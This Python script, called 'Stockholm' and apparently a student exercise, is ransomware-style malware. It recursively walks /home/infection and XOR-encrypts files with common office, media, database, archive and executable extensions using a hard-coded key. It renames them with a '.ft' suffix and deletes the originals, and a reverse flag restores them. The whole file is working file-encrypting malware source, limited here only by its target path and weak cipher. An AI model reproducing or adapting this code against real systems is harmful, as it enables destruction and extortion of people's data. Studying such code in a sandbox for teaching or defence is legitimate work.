#!/usr/bin/env python3

import argparse
import os

# docker cp <container_id>:/ruta/foto.jpg ./foto.jpg

# --- Colores ANSI ---
class C:
    BLUE = "\033[94m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    RED = "\033[91m"
    CYAN = "\033[96m"
    RESET = "\033[0m"

# --- Parser de argumentos ---
def arg_parser() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Stockholm program")
    parser.add_argument("-v", "--version", action="store_true", help="shows the version")
    parser.add_argument("-r", "--reverse", action="store_true", help="decrypts the files")
    parser.add_argument("-s", "--silent", action="store_true", help="silences the output")
    args = parser.parse_args()

    flags_num = sum(bool(f) for f in [args.version, args.reverse, args.silent])

    if args.version and flags_num > 1:
        parser.error("Invalid combination of flags.")

    return args


EXTENSIONS = [
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
    ".pdf", ".txt", ".rtf", ".odt", ".ods", ".jpg", ".jpeg",
    ".png", ".gif", ".bmp", ".tiff", ".tif", ".mp4", ".avi",
    ".mov", ".mp3", ".mkv", ".flv", ".sql", ".db", ".mdb",
    ".dll", ".sys", ".bat", ".ini", ".cfg", ".dat", ".csv",
    ".zip", ".rar", ".7z", ".tar", ".gzip", ".html", ".htm",
    ".xml", ".json", ".exe"
]

'''
Recorre cada carácter c del texto inside.
ord(c) convierte ese carácter a su código numérico Unicode.
^ key aplica XOR con la clave (key).
chr(...) vuelve a convertir el número resultante en carácter.
''.join(...) une todos los caracteres transformados en una sola cadena.
return devuelve esa nueva cadena “cifrada”.

Punto importante: XOR es simétrico.
Si vuelves a ejecutar exactamente la misma operación con la misma key, recuperas el texto original.

Ejemplo rápido:

texto original: A
ord('A') = 65
con key = 123: 65 ^ 123 = 58
chr(58) = ':'

Entonces A se transforma en :, y al aplicar otra vez XOR con 123, vuelve a A.
'''

KEY = b"1234567890123456"  # 16 bytes como en AES

def encrypt(inside: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(inside))

def desencrypt(inside: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(inside))

def poison(item_path: str, silent: bool):
    try:
        with open(item_path, "rb") as f:
            inside = f.read()
        encrypted = encrypt(inside, KEY)
        new_item_path = item_path + ".ft"
        with open(new_item_path, "wb") as f:
            f.write(encrypted)
        os.remove(item_path)
        if not silent:
            print(f"{C.GREEN}{item_path} has been infected{C.RESET}")
    except Exception as e:
        print(f"{C.RED}Error processing file {item_path}: {e}{C.RESET}")

def cure(item_path: str, silent: bool):
    try:
        with open(item_path, "rb") as f:
            inside = f.read()
        desencrypted = desencrypt(inside, KEY)
        new_item_path = item_path[:-3]  # Remove ".ft"
        with open(new_item_path, "wb") as f:
            f.write(desencrypted)
        os.remove(item_path)
        if not silent:
            print(f"{C.GREEN}{item_path} has been cured{C.RESET}")
    except Exception as e:
        print(f"{C.RED}Error processing file {item_path}: {e}{C.RESET}")

def find_all(directory_path: str, silent: bool, reverse: bool):
    try:
        for item in os.listdir(directory_path):
            item_path = os.path.join(directory_path, item)

            if os.path.isfile(item_path):
                if reverse and item_path.lower().endswith(".ft"):
                    cure(item_path, silent)
                elif not reverse and any(item_path.lower().endswith(ext) for ext in EXTENSIONS):
                    poison(item_path, silent)

            elif os.path.isdir(item_path):
                find_all(item_path, silent, reverse)
    except Exception as e:
        print(f"{C.RED}Error accessing directory {directory_path}: {e}{C.RESET}")


def main():
    args = arg_parser()

    if args.version:
        print("Stockholm version 1.0.0")
        return

    find_all("/home/infection", args.silent, args.reverse)

if __name__ == "__main__":
    main()